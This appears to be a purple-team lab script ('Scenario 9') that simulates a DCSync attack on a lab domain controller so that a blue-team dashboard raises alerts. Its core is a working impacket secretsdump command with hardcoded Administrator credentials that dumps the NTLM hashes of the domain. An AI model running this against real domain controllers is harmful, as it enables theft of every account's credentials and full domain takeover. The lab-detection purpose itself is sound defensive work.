#!/bin/bash
set -e

DC_IP="172.20.20.10"
DOMAIN="PURPLE.LAB"

echo "========================================================================"
echo " [SCENARIO 9] DCSync Attack (Total Active Directory Forest Compromise)"
echo " (Modeled on Mimikatz / Secretsdump Directory Replication Abuse)"
echo " MITRE ATT&CK: T1003.006 (DCSync - OS Credential Dumping)"
echo "========================================================================"

echo "[*] Step 1: Initiating MS-DRSR (Directory Replication Service Remote Protocol)..."
echo "[*] Requesting DRSGetNCChanges replication packet pretending to be a peer Domain Controller..."
sleep 1

python3 -m impacket.examples.secretsdump \
    "$DOMAIN/Administrator:P@ssw0rd123!@$DC_IP" \
    -just-dc-ntlm \
    -outputfile /workspace/dcsync_dump.txt || true

if [ -f /workspace/dcsync_dump.txt.ntds ]; then
    echo -e "\n[+] SUCCESS: DCSync NTDS Hash Extraction complete!"
    head -n 5 /workspace/dcsync_dump.txt.ntds
fi

echo ""
echo "[+] Scenario 9 Complete. Check Blue SOC Dashboard (:8443) for DCSync Replication alerts!"
